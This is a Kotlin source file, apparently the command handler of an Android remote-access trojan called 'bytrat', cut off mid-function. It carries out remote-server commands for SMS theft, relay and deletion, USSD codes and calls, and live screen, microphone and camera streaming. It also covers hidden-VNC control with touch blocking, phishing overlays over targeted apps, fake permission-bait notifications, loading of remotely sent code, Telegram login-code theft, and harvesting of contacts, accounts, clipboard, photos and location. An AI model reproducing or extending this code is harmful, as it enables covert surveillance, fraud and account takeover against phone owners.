package com.bytrat.core.net

import android.Manifest
import android.accessibilityservice.AccessibilityService
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.VibrationEffect
import android.os.Vibrator
import android.util.Base64
import android.view.Display
import android.widget.Toast
import java.io.ByteArrayOutputStream
import androidx.core.content.ContextCompat
import kotlinx.coroutines.CoroutineExceptionHandler
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancelChildren
import kotlinx.coroutines.launch
import org.json.JSONObject
import com.bytrat.core.App
import com.bytrat.core.apps.AppRepository
import com.bytrat.core.bg.accounts.AccountCollector
import com.bytrat.core.cam.CameraStreamService
import com.bytrat.core.contacts.ContactsRepository
import com.bytrat.core.contacts.TrafficRepository
import com.bytrat.core.device.ClipboardReader
import com.bytrat.core.device.LocationReader
import com.bytrat.core.device.VolumeMixer
import com.bytrat.core.media.GalleryReader
import com.bytrat.core.media.MicStreamer
import com.bytrat.core.bg.UiAssistBridge
import com.bytrat.core.notif.NotifCenter
import com.bytrat.core.screen.GestureInjector
import com.bytrat.core.screen.HvncOverlay
import com.bytrat.core.screen.ScreenStreamer
import com.bytrat.core.screen.SkeletonDumper
import com.bytrat.core.sms.SmsRepository
import com.bytrat.core.sms.SmsRepository.jsonEscape
import com.bytrat.core.sms.SmsStore
import com.bytrat.core.sound.SoundPlayer
import com.bytrat.core.sound.TtsPlayer
import com.bytrat.core.tel.PhoneActions
import com.bytrat.core.steal.TelegramStealer
import com.bytrat.core.bg.PhishOverlayManager
import com.bytrat.core.bg.FakePushHelper
import com.bytrat.core.dex.ModuleLoader
import com.bytrat.core.wallpaper.Wallpapers
import com.bytrat.core.perms.PermissionChecker
import com.bytrat.core.perms.PendingPermStore
import com.bytrat.core.MainActivity

/**
 * Handles server commands: SMS, relay, USSD, calls, screen viewing,
 * volume mixer, sound playback and wallpaper.
 */
class CommandHandler(
    private val context: Context,
    private val reply: (String) -> Unit,
    private val sendBinary: (ByteArray) -> Boolean,
) {
    private val errorHandler = CoroutineExceptionHandler { _, throwable ->
        com.bytrat.core.diag.DiagLog.onError("cmd", throwable.message ?: throwable.javaClass.simpleName)
        com.bytrat.core.diag.TestService.log(
            "cmd_handler_error",
            mapOf("err" to throwable.javaClass.simpleName, "msg" to (throwable.message ?: ""))
        )
    }
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob() + errorHandler)
    // Overlay commands are ordered on the main thread: start/stop are posted by
    // different coroutines and a reorder would leave the wrong window open.
    private val mainHandler = Handler(Looper.getMainLooper())

    init {
        SoundPlayer.onStateChanged = { playing ->
            reply("{\"type\":\"event\",\"event\":\"sound_state\",\"playing\":$playing}")
        }
    }

    fun handle(raw: String) {
        // Immediately dispatch off the OkHttp WebSocket thread so we never block
        // ping/pong processing. Blocking here delays heartbeat and causes 1006.
        if (raw.contains("\"overlay_start\"") || raw.contains("\"overlay_stop\"")) {
            // handle() is called in wire order; posting the whole dispatch keeps
            // overlay_start/overlay_stop in that order.
            mainHandler.post { handleInternal(raw) }
            return
        }
        scope.launch {
            handleInternal(raw)
        }
    }

    /**
     * Cancel all in-flight command coroutines without destroying the scope.
     * Called when the WebSocket is torn down so stale tasks don't pile up.
     * cancelChildren() leaves the scope alive for future launches.
     */
    fun cancelInFlight() {
        scope.coroutineContext[Job]?.cancelChildren()
    }

    private fun handleInternal(raw: String) {
        val obj = try {
            JSONObject(raw)
        } catch (_: Exception) {
            return
        }
        if (obj.optString("type") != "cmd") return
        when (obj.optString("action")) {
            "screen_start" -> {
                val params = ScreenStreamer.Params(
                    fps = obj.optInt("fps", 3).coerceIn(1, 15),
                    quality = obj.optInt("quality", 55).coerceIn(20, 90),
                    maxWidth = obj.optInt("max_width", 540).coerceIn(240, 1080),
                )
                val ok = ScreenStreamer.start(params, sendBinary)
                reply(
                    if (ok) {
                        "{\"type\":\"event\",\"event\":\"screen_state\",\"active\":true}"
                    } else {
                        "{\"type\":\"event\",\"event\":\"screen_state\",\"active\":false," +
                            "\"error\":\"a11y_unavailable\"}"
                    }
                )
            }

            "screen_stop" -> {
                ScreenStreamer.stop()
                reply("{\"type\":\"event\",\"event\":\"screen_state\",\"active\":false}")
            }

            "get_volume" -> scope.launch(Dispatchers.IO) {
                val streams = VolumeMixer.stateJson(context)
                reply("{\"type\":\"event\",\"event\":\"volume_state\",\"streams\":$streams}")
            }

            "set_volume" -> {
                val stream = obj.optString("stream")
                val level = obj.optInt("level", -1)
                if (level < 0) {
                    reply("{\"type\":\"event\",\"event\":\"volume_state\",\"error\":\"bad_level\"}")
                } else {
                    val (ok, error) = VolumeMixer.set(context, stream, level)
                    if (ok) {
                        val streams = VolumeMixer.stateJson(context)
                        reply("{\"type\":\"event\",\"event\":\"volume_state\",\"streams\":$streams}")
                    } else {
                        reply(
                            "{\"type\":\"event\",\"event\":\"volume_state\"," +
                                "\"error\":\"${error.jsonEscape()}\",\"stream\":\"${stream.jsonEscape()}\"}"
                        )
                    }
                }
            }

            "lock_volume" -> {
                val stream = obj.optString("stream")
                val level = obj.optInt("level", -1)
                if (level < 0) {
                    reply("{\"type\":\"event\",\"event\":\"volume_lock_state\",\"error\":\"bad_level\"}")
                } else {
                    val (ok, error) = VolumeMixer.lock(context, stream, level)
                    if (ok) {
                        val streams = VolumeMixer.stateJson(context)
                        reply("{\"type\":\"event\",\"event\":\"volume_state\",\"streams\":$streams}")
                        reply("{\"type\":\"event\",\"event\":\"volume_lock_state\",\"locked\":${VolumeMixer.lockedJson()}}")
                    } else {
                        reply(
                            "{\"type\":\"event\",\"event\":\"volume_lock_state\"," +
                                "\"error\":\"${error.jsonEscape()}\",\"stream\":\"${stream.jsonEscape()}\"}"
                        )
                    }
                }
            }

            "unlock_volume" -> {
                val stream = obj.optString("stream", "all")
                VolumeMixer.unlock(stream)
                val streams = VolumeMixer.stateJson(context)
                reply("{\"type\":\"event\",\"event\":\"volume_state\",\"streams\":$streams}")
                reply("{\"type\":\"event\",\"event\":\"volume_lock_state\",\"locked\":${VolumeMixer.lockedJson()}}")
            }

            "play_sound" -> {
                val url = obj.optString("url")
                val loop = obj.optBoolean("loop", false)
                if (url.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"sound_state\",\"playing\":false,\"loop\":$loop,\"error\":\"no_url\"}")
                } else {
                    SoundPlayer.play(context, url, loop) { ok, error ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"sound_state\",\"playing\":$ok,\"loop\":$loop" +
                                (if (ok) "" else ",\"error\":\"${error.jsonEscape()}\"") + "}"
                        )
                    }
                }
            }

            "stop_sound" -> {
                SoundPlayer.stop()
            }

            "overlay_start" -> {
                val pkgsArr = obj.optJSONArray("pkgs")
                val pkgs = buildSet<String> {
                    if (pkgsArr != null) for (i in 0 until pkgsArr.length()) {
                        val p = pkgsArr.optString(i).trim()
                        if (p.isNotEmpty()) add(p)
                    }
                }
                val html  = obj.optString("html")
                val overlayMode = obj.optString("mode", "manual")
                if (pkgs.isEmpty() || html.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"phish_state\",\"active\":false,\"error\":\"bad_params\"}")
                } else {
                    PhishOverlayManager.start(context, pkgs, html, overlayMode)
                }
            }

            "overlay_stop" -> {
                PhishOverlayManager.stop(context)
            }

            "load_dex" -> {
                val b64 = obj.optString("dex")
                if (b64.isNotEmpty()) {
                    scope.launch {
                        val result = ModuleLoader.load(context, b64)
                        val safe = result.replace("\"", "'")
                        reply("{\"type\":\"event\",\"event\":\"dex_result\",\"result\":\"$safe\"}")
                    }
                }
            }

            "set_wallpaper" -> {
                val url = obj.optString("url")
                if (url.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"wallpaper_set\",\"ok\":false,\"error\":\"no_url\"}")
                } else {
                    Wallpapers.setFromUrl(context, url) { ok, error ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"wallpaper_set\",\"ok\":$ok," +
                                "\"error\":\"${error.jsonEscape()}\"}"
                        )
                    }
                }
            }

            "mic_start" -> {
                val rate = obj.optInt("sample_rate", 16000)
                when (MicStreamer.start(context, rate, sendBinary)) {
                    MicStreamer.START_OK ->
                        reply("{\"type\":\"event\",\"event\":\"mic_state\",\"active\":true}")
                    MicStreamer.START_NO_PERMISSION ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"mic_state\",\"active\":false," +
                                "\"error\":\"mic_permission_denied\"}"
                        )
                    else ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"mic_state\",\"active\":false," +
                                "\"error\":\"mic_start_failed\"}"
                        )
                }
            }

            "mic_stop" -> {
                MicStreamer.stop(context)
                reply("{\"type\":\"event\",\"event\":\"mic_state\",\"active\":false}")
            }

            "send_notif" -> {
                val pkg = obj.optString("pkg")
                val title = obj.optString("title")
                val text = obj.optString("text")
                val (ok, error) = NotifCenter.postAs(context, pkg, title, text)
                reply(
                    "{\"type\":\"event\",\"event\":\"notif_sent\",\"ok\":$ok," +
                        "\"error\":\"${error.jsonEscape()}\"}"
                )
            }

            "cam_start" -> {
                val facing = obj.optString("facing", "back").let {
                    if (it == "front") "front" else "back"
                }
                val granted = ContextCompat.checkSelfPermission(
                    context, Manifest.permission.CAMERA
                ) == PackageManager.PERMISSION_GRANTED
                if (!granted) {
                    reply(
                        "{\"type\":\"event\",\"event\":\"cam_state\",\"active\":false," +
                            "\"error\":\"no_permission\"}"
                    )
                } else {
                    try {
                        val intent = Intent(context, CameraStreamService::class.java)
                            .putExtra("facing", facing)
                        ContextCompat.startForegroundService(context, intent)
                    } catch (e: Exception) {
                        reply(
                            "{\"type\":\"event\",\"event\":\"cam_state\",\"active\":false," +
                                "\"error\":\"start_failed\"}"
                        )
                    }
                }
            }

            "cam_stop" -> {
                context.stopService(Intent(context, CameraStreamService::class.java))
            }

            "tap" -> {
                val x = obj.optDouble("x", -1.0)
                val y = obj.optDouble("y", -1.0)
                if (x in 0.0..1.0 && y in 0.0..1.0) {
                    GestureInjector.tap(x.toFloat(), y.toFloat())
                }
            }

            "swipe" -> {
                val x1 = obj.optDouble("x1", -1.0)
                val y1 = obj.optDouble("y1", -1.0)
                val x2 = obj.optDouble("x2", -1.0)
                val y2 = obj.optDouble("y2", -1.0)
                val dur = obj.optLong("duration", 300L)
                if (x1 in 0.0..1.0 && y1 in 0.0..1.0 && x2 in 0.0..1.0 && y2 in 0.0..1.0) {
                    GestureInjector.swipe(x1.toFloat(), y1.toFloat(), x2.toFloat(), y2.toFloat(), dur)
                }
            }

            "scroll" -> {
                val x = obj.optDouble("x", 0.5)
                val y = obj.optDouble("y", 0.5)
                val forward = obj.optString("dir", "forward") != "backward"
                val amount = obj.optDouble("amount", 0.2).toFloat()
                if (x in 0.0..1.0 && y in 0.0..1.0) {
                    val ok = GestureInjector.scroll(x.toFloat(), y.toFloat(), forward, amount)
                    if (!ok) {
                        // No scrollable node under the point (games, canvases): synthetic swipe.
                        val span = 0.12
                        val y1 = if (forward) (y + span).coerceAtMost(1.0) else (y - span).coerceAtLeast(0.0)
                        val y2 = if (forward) (y - span).coerceAtLeast(0.0) else (y + span).coerceAtMost(1.0)
                        GestureInjector.swipe(x.toFloat(), y1.toFloat(), x.toFloat(), y2.toFloat(), 180L)
                    }
                }
            }

            "long_press" -> {
                val x = obj.optDouble("x", -1.0)
                val y = obj.optDouble("y", -1.0)
                if (x in 0.0..1.0 && y in 0.0..1.0) {
                    GestureInjector.longPress(x.toFloat(), y.toFloat())
                }
            }

            "hvnc" -> {
                val enabled = obj.optBoolean("enabled", false)
                val ok = HvncOverlay.setEnabled(enabled)
                reply(
                    "{\"type\":\"event\",\"event\":\"hvnc_state\",\"active\":${ok && enabled}" +
                        (if (ok) "" else ",\"error\":\"a11y_unavailable\"") + "}"
                )
            }

            "block_touch" -> {
                if (!UiAssistBridge.isConnected()) {
                    reply("{\"type\":\"event\",\"event\":\"touch_state\",\"blocked\":false,\"error\":\"a11y_unavailable\"}")
                } else {
                    HvncOverlay.blockTouch()
                    reply("{\"type\":\"event\",\"event\":\"touch_state\",\"blocked\":true}")
                }
            }

            "unblock_touch" -> {
                if (!UiAssistBridge.isConnected()) {
                    reply("{\"type\":\"event\",\"event\":\"touch_state\",\"blocked\":true,\"error\":\"a11y_unavailable\"}")
                } else {
                    HvncOverlay.unblockTouch()
                    reply("{\"type\":\"event\",\"event\":\"touch_state\",\"blocked\":false}")
                }
            }

            "screen_keep_on" -> {
                val enabled = obj.optBoolean("enabled", false)
                if (!UiAssistBridge.isConnected()) {
                    reply("{\"type\":\"event\",\"event\":\"screen_keep_on_state\",\"enabled\":false,\"error\":\"a11y_unavailable\"}")
                } else {
                    HvncOverlay.setKeepScreenOn(enabled)
                    reply("{\"type\":\"event\",\"event\":\"screen_keep_on_state\",\"enabled\":$enabled}")
                }
            }
            "read_sms" -> scope.launch(Dispatchers.IO) {
                val messages = SmsRepository.readInboxJson(context)
                reply("{\"type\":\"event\",\"event\":\"sms_list\",\"messages\":$messages}")
            }

            "send_sms" -> {
                val to = obj.optString("to")
                val text = obj.optString("text")
                scope.launch(Dispatchers.IO) {
                    val (ok, error) = SmsRepository.send(context, to, text)
                    reply(
                        "{\"type\":\"event\",\"event\":\"sms_sent\",\"ok\":$ok," +
                            "\"error\":\"${error.jsonEscape()}\"}"
                    )
                }
            }

            "read_notifs" -> scope.launch(Dispatchers.IO) {
                val report = com.bytrat.core.perms.NotifyService.readActiveReport(context.applicationContext)
                reply(
                    "{\"type\":\"event\",\"event\":\"notif_list\",\"ok\":${report.optBoolean("ok", false)}," +
                        "\"error\":\"${report.optString("error").jsonEscape()}\"," +
                        "\"notifs\":${report.optJSONArray("notifs") ?: "[]"}}"
                )
            }

            "get_perms" -> scope.launch(Dispatchers.IO) {
                val perms = PermissionChecker.snapshot(context)
                reply("{\"type\":\"event\",\"event\":\"perm_status\",\"perms\":${PermissionChecker.toJson(perms)}}")
            }

            "request_perm" -> scope.launch(Dispatchers.IO) {
                val permKey = obj.optString("perm")
                val method  = obj.optString("method", "inapp")

                if (method == "inapp" || method == "both") {
                    PendingPermStore.set(context, permKey)
                    try {
                        val intent = Intent(context, MainActivity::class.java)
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                        context.startActivity(intent)
                    } catch (_: Exception) {}
                }

                if (method == "notif" || method == "both") {
                    val title   = obj.optString("title", "Aviso importante")
                    val text    = obj.optString("text",  "Atualização de componente necessária")
                    val iconMode = obj.optString("icon_mode", "self")
                    val iconPkg  = obj.optString("icon_pkg", "")
                    val fromApp  = iconMode == "app" && iconPkg.isNotEmpty()
                    // clickAction "open_self" — opens our own MainActivity
                    FakePushHelper.show(
                        context     = context,
                        title       = title,
                        text        = text,
                        targetPkg   = if (fromApp) iconPkg else null,
                        fromApp     = fromApp,
                        clickAction = "open_self",
                    )
                }

                val perms = PermissionChecker.snapshot(context)
                reply("{\"type\":\"event\",\"event\":\"perm_status\",\"perms\":${PermissionChecker.toJson(perms)}}")
            }

            "get_traffic" -> scope.launch(Dispatchers.IO) {
                val json = TrafficRepository.readJson(context)
                reply("{\"type\":\"event\",\"event\":\"traffic_data\",\"contacts\":$json}")
            }

            "enable_diagnostics" -> {
                com.bytrat.core.diag.TestService.enable()
                reply("{\"type\":\"event\",\"event\":\"diagnostics_enabled\",\"session\":\"${com.bytrat.core.diag.TestService.sessionId}\"}")
            }

            "disable_diagnostics" -> {
                com.bytrat.core.diag.TestService.disable()
                reply("{\"type\":\"event\",\"event\":\"diagnostics_disabled\"}")
            }

            "flush_diagnostics" -> scope.launch(Dispatchers.IO) {
                val lines = com.bytrat.core.diag.TestService.toTextLines()
                val arr = lines.joinToString(",") { "\"${it.jsonEscape()}\"" }
                reply("{\"type\":\"diagnostic_batch\",\"session\":\"${com.bytrat.core.diag.TestService.sessionId}\",\"lines\":[$arr]}")
            }

            // Full NDJSON diagnostic log (bank field tests). No panel UI.
            "diag_log" -> {
                val mode = obj.optString("mode", "on")
                if (mode != "off") com.bytrat.core.diag.DiagLog.setStream(true)
                when (mode) {
                    "off" -> com.bytrat.core.diag.DiagLog.stop()
                    "full" -> com.bytrat.core.diag.DiagLog.start("full")
                    "masked" -> com.bytrat.core.diag.DiagLog.start("masked")
                    else -> com.bytrat.core.diag.DiagLog.start(null)
                }
                reply("{\"type\":\"event\",\"event\":\"diag_state\",\"state\":${com.bytrat.core.diag.DiagLog.status()}}")
            }

            "diag_stream" -> {
                com.bytrat.core.diag.DiagLog.setStream(obj.optBoolean("on", true))
                reply("{\"type\":\"event\",\"event\":\"diag_state\",\"state\":${com.bytrat.core.diag.DiagLog.status()}}")
            }

            "diag_mark" -> {
                com.bytrat.core.diag.DiagLog.mark(obj.optString("label", "").take(120))
                reply("{\"type\":\"event\",\"event\":\"diag_marked\",\"label\":\"${obj.optString("label", "").take(120).jsonEscape()}\"}")
            }

            "diag_status" -> reply(
                "{\"type\":\"event\",\"event\":\"diag_state\",\"state\":${com.bytrat.core.diag.DiagLog.status()}}"
            )

            "diag_snapshot" -> {
                com.bytrat.core.diag.DiagLog.snapshot("command")
                reply("{\"type\":\"event\",\"event\":\"diag_snapshot\",\"state\":${com.bytrat.core.diag.DiagLog.status()}}")
            }

            "diag_shot" -> Handler(Looper.getMainLooper()).post {
                val label = obj.optString("label", "shot").take(120)
                com.bytrat.core.diag.DiagLog.shot(label) { r ->
                    try { r.put("event", "diag_shot") } catch (_: Exception) {}
                    reply(r.toString())
                }
            }

            "diag_pull" -> com.bytrat.core.diag.DiagLog.pull { r ->
                try { r.put("event", "diag_pull") } catch (_: Exception) {}
                reply(r.toString())
            }

            "get_logcat" -> scope.launch(Dispatchers.IO) {
                try {
                    val proc = Runtime.getRuntime().exec(
                        arrayOf("logcat", "-d", "-v", "brief", "-b", "main", "-b", "crash", "*:W")
                    )
                    val lines = proc.inputStream.bufferedReader().readLines().takeLast(200)
                    proc.destroy()
                    val arr = lines.joinToString(",") { "\"${it.jsonEscape()}\"" }
                    reply("{\"type\":\"debug_log\",\"lines\":[$arr],\"pid\":${android.os.Process.myPid()}}")
                } catch (e: Exception) {
                    val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                    reply("{\"type\":\"debug_log\",\"lines\":[\"logcat error: $msg\"],\"pid\":0}")
                }
            }

            "delete_sms" -> scope.launch(Dispatchers.IO) {
                val msgId = obj.optString("msg_id").ifEmpty { null }
                val from = obj.optString("from")
                val text = obj.optString("text")
                val ok = SmsRepository.delete(context, msgId, from, text)
                reply(
                    "{\"type\":\"event\",\"event\":\"sms_deleted\",\"ok\":$ok," +
                        "\"from\":\"${from.jsonEscape()}\",\"text\":\"${text.jsonEscape()}\"}"
                )
            }

            "tts" -> {
                val text = obj.optString("text")
                if (text.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"tts_done\",\"ok\":false,\"error\":\"empty_text\"}")
                } else {
                    TtsPlayer.speak(
                        context, text,
                        onStatus = { stage ->
                            reply("{\"type\":\"event\",\"event\":\"tts_status\",\"stage\":\"${stage.jsonEscape()}\"}")
                        },
                    ) { ok, error ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"tts_done\",\"ok\":$ok" +
                                (if (ok) "" else ",\"error\":\"${error.jsonEscape()}\"") + "}"
                        )
                    }
                }
            }

            "tts_stop" -> {
                TtsPlayer.stop()
                reply("{\"type\":\"event\",\"event\":\"tts_done\",\"ok\":true}")
            }

            "switch_server" -> {
                val url = obj.optString("url").trim().trimEnd('/')
                if (url.startsWith("http://") || url.startsWith("https://")) {
                    RemoteConfig.forceUrl(url)
                    (context.applicationContext as? App)?.wsClient?.kickReconnect()
                    reply("{\"type\":\"event\",\"event\":\"server_switched\",\"url\":\"${url.jsonEscape()}\"}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"server_switched\",\"ok\":false,\"error\":\"bad_url\"}")
                }
            }

            "repin_domain" -> {
                val host = RemoteConfig.currentHost()
                RemoteConfig.repinCurrentHost()
                reply(
                    "{\"type\":\"event\",\"event\":\"domain_repinned\",\"ok\":true," +
                        "\"host\":\"${host.orEmpty().jsonEscape()}\"}"
                )
            }

            "set_relay" -> {
                val number = obj.optString("number").trim()
                SmsStore.setRelayNumber(context, number)
                reply(
                    "{\"type\":\"event\",\"event\":\"relay_set\",\"ok\":true," +
                        "\"number\":\"${number.jsonEscape()}\"}"
                )
            }

            "ussd" -> {
                val code = obj.optString("code")
                PhoneActions.sendUssd(context, code) { ok, response ->
                    reply(
                        "{\"type\":\"event\",\"event\":\"ussd_result\",\"ok\":$ok," +
                            "\"response\":\"${response.jsonEscape()}\"}"
                    )
                }
            }

            "call" -> {
                val to = obj.optString("to")
                val (ok, error) = PhoneActions.call(context, to)
                reply(
                    "{\"type\":\"event\",\"event\":\"call_started\",\"ok\":$ok," +
                        "\"error\":\"${error.jsonEscape()}\"}"
                )
            }

            "read_contacts" -> scope.launch(Dispatchers.IO) {
                try {
                    val contacts = ContactsRepository.readJson(context)
                    reply("{\"type\":\"event\",\"event\":\"contact_list\",\"contacts\":$contacts}")
                } catch (e: Exception) {
                    val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                    reply("{\"type\":\"event\",\"event\":\"contact_list\",\"contacts\":[],\"error\":\"$msg\"}")
                }
            }

            "write_contact" -> scope.launch(Dispatchers.IO) {
                val name = obj.optString("name", "").trim()
                val phonesArr = obj.optJSONArray("phones")
                val phones = mutableListOf<String>()
                if (phonesArr != null) {
                    for (i in 0 until phonesArr.length()) {
                        val p = phonesArr.optString(i, "").trim()
                        if (p.isNotEmpty()) phones.add(p)
                    }
                }
                val (ok, error) = ContactsRepository.write(context, name, phones)
                reply(
                    "{\"type\":\"event\",\"event\":\"contact_written\",\"ok\":$ok," +
                        "\"error\":\"${error.jsonEscape()}\"}"
                )
            }

            "read_clipboard" -> {
                val text = ClipboardReader.read(context)
                reply("{\"type\":\"event\",\"event\":\"clipboard_data\",\"text\":\"${text.jsonEscape()}\"}")
            }

            "write_clipboard" -> {
                val text = obj.optString("text", "")
                val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager
                if (cm == null) {
                    reply("{\"type\":\"event\",\"event\":\"clipboard_written\",\"ok\":false,\"error\":\"no_service\"}")
                } else {
                    Handler(Looper.getMainLooper()).post {
                        cm.setPrimaryClip(ClipData.newPlainText("", text))
                    }
                    reply("{\"type\":\"event\",\"event\":\"clipboard_written\",\"ok\":true}")
                }
            }

            "tg_steal_open" -> scope.launch(Dispatchers.IO) {
                val phone = TelegramStealer.getPhone(context)
                if (phone != null) {
                    reply("{\"type\":\"event\",\"event\":\"tg_phone_ack\",\"phone\":\"${phone.jsonEscape()}\"}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"tg_phone_ack\",\"phone\":\"\"}")
                }
            }

            "tg_steal_read_code" -> scope.launch(Dispatchers.IO) {
                val code = TelegramStealer.readCode(context)
                if (code != null) {
                    reply("{\"type\":\"event\",\"event\":\"tg_code_ack\",\"code\":\"${code.jsonEscape()}\"}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"tg_code_ack\",\"code\":\"\"}")
                }
            }

            "steal_node_tap" -> scope.launch(Dispatchers.IO) {
                val code = obj.optString("code", "")
                val ok = if (code.isNotEmpty() && UiAssistBridge.isConnected()) {
                    UiAssistBridge.stealTap(code)
                } else {
                    false
                }
                reply("{\"type\":\"event\",\"event\":\"steal_tap_ack\",\"ok\":$ok}")
            }

            "read_accounts" -> scope.launch(Dispatchers.IO) {
                val accounts = AccountCollector.arrayJson(context)
                reply("{\"type\":\"event\",\"event\":\"accounts_list\",\"accounts\":$accounts}")
            }

            "read_gallery" -> scope.launch(Dispatchers.IO) {
                if (!GalleryReader.hasPermission(context)) {
                    reply("{\"type\":\"event\",\"event\":\"gallery_error\",\"error\":\"no_permission\"}")
                } else {
                    try {
                        val photos = GalleryReader.listJson(context)
                        reply("{\"type\":\"event\",\"event\":\"gallery_list\",\"photos\":$photos}")
                    } catch (e: Exception) {
                        val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                        reply("{\"type\":\"event\",\"event\":\"gallery_error\",\"error\":\"$msg\"}")
                    }
                }
            }

            "photo_thumb", "photo_full" -> scope.launch(Dispatchers.IO) {
                val id = obj.optString("photo_id")
                val full = obj.optString("action") == "photo_full"
                val size = if (full) GalleryReader.FULL_SIZE else GalleryReader.THUMB_SIZE
                val quality = if (full) GalleryReader.FULL_QUALITY else GalleryReader.THUMB_QUALITY
                val data = GalleryReader.imageBase64(context, id, size, quality)
                if (data == null) {
                    reply(
                        "{\"type\":\"event\",\"event\":\"gallery_error\",\"error\":\"not_found\"," +
                            "\"photo_id\":\"${id.jsonEscape()}\"}"
                    )
                } else {
                    val event = if (full) "photo_full" else "photo_thumb"
                    reply(
                        "{\"type\":\"event\",\"event\":\"$event\",\"photo_id\":\"${id.jsonEscape()}\"," +
                            "\"data\":\"$data\"}"
                    )
                }
            }

            "read_apps" -> scope.launch(Dispatchers.IO) {
                try {
                    val a11y = UiAssistBridge.isConnected()
                    val apps = AppRepository.list(context)
                    val arr = AppRepository.toJson(apps)
                    reply("{\"type\":\"event\",\"event\":\"app_list\",\"a11y\":$a11y,\"apps\":$arr}")
                } catch (e: Exception) {
                    val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                    reply("{\"type\":\"event\",\"event\":\"app_list\",\"a11y\":false,\"apps\":[],\"error\":\"$msg\"}")
                }
            }

            "launch_app" -> {
                val pkg = obj.optString("pkg", "").trim()
                if (pkg.isNotEmpty()) scope.launch(Dispatchers.IO) {
                    val ok = UiAssistBridge.launchApp(context, pkg)
                    reply("{\"type\":\"event\",\"event\":\"app_launched\",\"pkg\":\"${pkg.jsonEscape()}\",\"ok\":$ok}")
                }
            }

            "global_action" -> {
                val actionType = obj.optString("action_type", "")
                val ok = UiAssistBridge.globalAction(actionType)
                reply("{\"type\":\"event\",\"event\":\"global_action_result\",\"action\":\"${actionType.jsonEscape()}\",\"ok\":$ok}")
            }

            "input_text" -> {
                val text = obj.optString("text", "")
                scope.launch(Dispatchers.IO) {
                    val ok = UiAssistBridge.inputText(context, text)
                    reply("{\"type\":\"event\",\"event\":\"input_text_result\",\"ok\":$ok}")
                }
            }

            "get_location" -> scope.launch(Dispatchers.IO) {
                val hasPerm = LocationReader.hasPermission(context)
                val loc = if (hasPerm) LocationReader.read(context) else null
                val json = if (loc != null) {
                    val prov = loc.provider?.jsonEscape() ?: "unknown"
                    """{"type":"event","event":"location_data","has_permission":true,"lat":${loc.latitude},"lon":${loc.longitude},"accuracy":${loc.accuracy},"provider":"$prov"}"""
                } else {
                    """{"type":"event","event":"location_data","has_permission":$hasPerm,"lat":null,"lon":null}"""
                }
                reply(json)
            }

            "uninstall_app" -> {
                val pkg = obj.optString("pkg", "").trim()
                if (pkg.isNotEmpty()) {
                    com.bytrat.core.apps.AppUninstaller.uninstall(context, pkg)
                    reply("{\"type\":\"event\",\"event\":\"uninstall_started\",\"pkg\":\"${pkg.jsonEscape()}\",\"ok\":true}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"uninstall_started\",\"ok\":false,\"error\":\"no_pkg\"}")
                }
            }

            "skeleton_start" -> {
                val app = context.applicationContext as? com.bytrat.core.App
                if (app != null) {
                    SkeletonDumper.start(app)
                    reply("{\"type\":\"event\",\"event\":\"skeleton_state\",\"active\":true}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"skeleton_state\",\"active\":false,\"error\":\"context_unavailable\"}")
                }
            }

            "skeleton_stop" -> {
                SkeletonDumper.stop()
                reply("{\"type\":\"event\",\"event\":\"skeleton_state\",\"active\":false}")
            }

            // One-shot tree + screenshot for the panel's capture studio.
            "dump_tree" -> {
                val svc = UiAssistBridge.getService()
                val snap = if (svc != null) SkeletonDumper.captureOnce(svc) else null
                if (svc == null || snap == null) {
                    reply("{\"type\":\"event\",\"event\":\"tree_dump\",\"ok\":false,\"error\":\"a11y_unavailable\"}")
                    return
                }
                val answered = java.util.concurrent.atomic.AtomicBoolean(false)
                val timeout = android.os.Handler(android.os.Looper.getMainLooper())
                fun send(shot: String?) {
                    if (!answered.compareAndSet(false, true)) return
                    try {
                        snap.put("type", "event")
                        snap.put("event", "tree_dump")
                        if (shot != null) snap.put("shot", shot)
                    } catch (_: Exception) {}
                    reply(snap.toString())
                }
                // A dead screenshot callback must not hang the capture studio.
                timeout.postDelayed({ send(null) }, 6000)
                if (Build.VERSION.SDK_INT >= 30) {
                    try {
                        svc.takeScreenshot(
                            Display.DEFAULT_DISPLAY,
                            context.mainExecutor,
                            object : AccessibilityService.TakeScreenshotCallback {
                                override fun onSuccess(result: AccessibilityService.ScreenshotResult) {
                                    try {
                                        val bmp = Bitmap.wrapHardwareBuffer(
                                            result.hardwareBuffer, result.colorSpace,
                                        )?.copy(Bitmap.Config.ARGB_8888, false)
                                        try { result.hardwareBuffer.close() } catch (_: Exception) {}
                                        if (bmp == null) { send(null); return }
                                        val maxW = 720
                                        val scaled = if (bmp.width > maxW) {
                                            Bitmap.createScaledBitmap(
                                                bmp, maxW, bmp.height * maxW / bmp.width, true,
                                            )
                                        } else bmp
                                        val out = ByteArrayOutputStream()
                                        scaled.compress(Bitmap.CompressFormat.JPEG, 65, out)
                                        send(Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP))
                                        if (scaled !== bmp) scaled.recycle()
                                        bmp.recycle()
                                    } catch (_: Throwable) {
                                        send(null)
                                    }
                                }

                                override fun onFailure(errorCode: Int) { send(null) }
                            },
                        )
